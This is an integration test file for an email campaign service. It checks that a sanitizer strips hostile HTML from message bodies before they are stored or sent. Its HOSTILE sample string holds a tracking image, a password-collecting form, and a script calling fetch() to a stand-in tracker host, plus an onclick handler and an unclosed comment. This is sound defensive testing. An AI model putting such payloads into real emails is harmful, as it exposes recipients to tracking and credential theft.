// test/integration/sent-words-cleaned.test.ts
//
// The words of a Group email, and of its test, leave only as the letter cleaner writes them
// (functions/utils/mail/sentWords.ts). A request made by hand, past the page, once stored and sent the sender's HTML as
// typed: a picture fetched from another site (which tells that site who opened the email), a form, a script, and an
// unclosed comment that swallows everything after the words, the footer among it. Every name and address is made up;
// nothing leaves the harness.
import { env } from 'cloudflare:test'
import { beforeEach, describe, expect, it } from 'vitest'
import { onRequestPost as campaignsPost } from '../../functions/api/admin/campaigns'
import { onRequestPost as testPost } from '../../functions/api/admin/campaigns/test'
import { processCampaign } from '../../functions/utils/admin/campaigns'
import { WORDS_EMPTY, WORDS_NOT_CLEAN, sentWords } from '../../functions/utils/mail/sentWords'
import { seedAdmin } from './factories'
import { emailOutbox, flushWaitUntil, invoke, resetHarness } from './harness'
import { bindings } from './mailRuns'

const HOSTILE =
  '<p>Hello <strong>members</strong>, see <a href="https://example.org/a">this</a>.</p>' +
  '<img src="https://tracker.example/open.gif?who=1">' +
  '<form action="https://tracker.example/take"><input name="password"></form>' +
  '<script>fetch("https://tracker.example")</script>' +
  '<p style="display:none" onclick="x()">Hidden</p>'

beforeEach(resetHarness)

describe('the words of a Group email are the letter cleaner\'s', () => {
  it('a send stores and sends the cleaned words: no outside picture, form, script, style or handler', async () => {
    const admin = await seedAdmin()
    const result = await invoke(campaignsPost, { as: admin, method: 'POST', body: { subject: 'Cleaned sample', bodyHtml: HOSTILE, extraEmails: ['reader@cleaned.test.lca'], onlySelected: true } })
    expect(result.status).toBe(201)
    const { campaignId } = await result.json<{ campaignId: string }>()
    const stored = await env.DB.prepare('SELECT body_html FROM email_campaigns WHERE id = ?').bind(campaignId).first<{ body_html: string }>()
    for (const gone of ['tracker.example', '<img', '<form', '<input', '<script', 'display:none', 'onclick']) expect(stored?.body_html, gone).not.toContain(gone)
    expect(stored?.body_html).toContain('<strong>members</strong>')
    expect(stored?.body_html).toContain('<a href="https://example.org/a">this</a>')

    await flushWaitUntil()
    await processCampaign(bindings, campaignId)
    const mail = emailOutbox.filter((m) => m.to === 'reader@cleaned.test.lca')
    expect(mail.length).toBeGreaterThan(0)
    for (const m of mail) for (const gone of ['tracker.example', '<form', '<script', 'onclick']) expect(m.html, gone).not.toContain(gone)
  })

  it('a test send is cleaned the same way', async () => {
    const admin = await seedAdmin()
    const own = (await env.DB.prepare('SELECT email FROM members WHERE id = ?').bind(admin).first<{ email: string }>())!.email
    const result = await invoke(testPost, { as: admin, method: 'POST', body: { email: own, subject: 'Cleaned sample', bodyHtml: HOSTILE } })
    expect(result.status).toBe(200)
    const mail = emailOutbox.filter((m) => m.to === own)
    expect(mail).toHaveLength(1)
    for (const gone of ['tracker.example', '<form', '<script', 'onclick']) expect(mail[0].html, gone).not.toContain(gone)
    expect(mail[0].html).toContain('<strong>members</strong>')
  })

  it('words that open a comment and never close it, which would swallow the footer, do not reach past their own end', async () => {
    const words = await sentWords(env as never, '<p>Words</p><!-- ')
    if (words instanceof Response) expect(await words.json()).toEqual({ error: WORDS_NOT_CLEAN })
    else expect(words.cleaned).not.toContain('<!--')
  })

  it('words that are nothing once cleaned are refused, and nothing is stored or sent', async () => {
    const admin = await seedAdmin()
    const result = await invoke(campaignsPost, { as: admin, method: 'POST', body: { subject: 'Only a script', bodyHtml: '<script>1</script>', extraEmails: ['reader@cleaned.test.lca'], onlySelected: true } })
    expect(result.status).toBe(400)
    expect(await result.json()).toEqual({ error: WORDS_EMPTY })
    expect(await env.DB.prepare("SELECT COUNT(*) AS n FROM email_campaigns WHERE subject = 'Only a script'").first()).toEqual({ n: 0 })
    expect(emailOutbox).toHaveLength(0)
  })
})
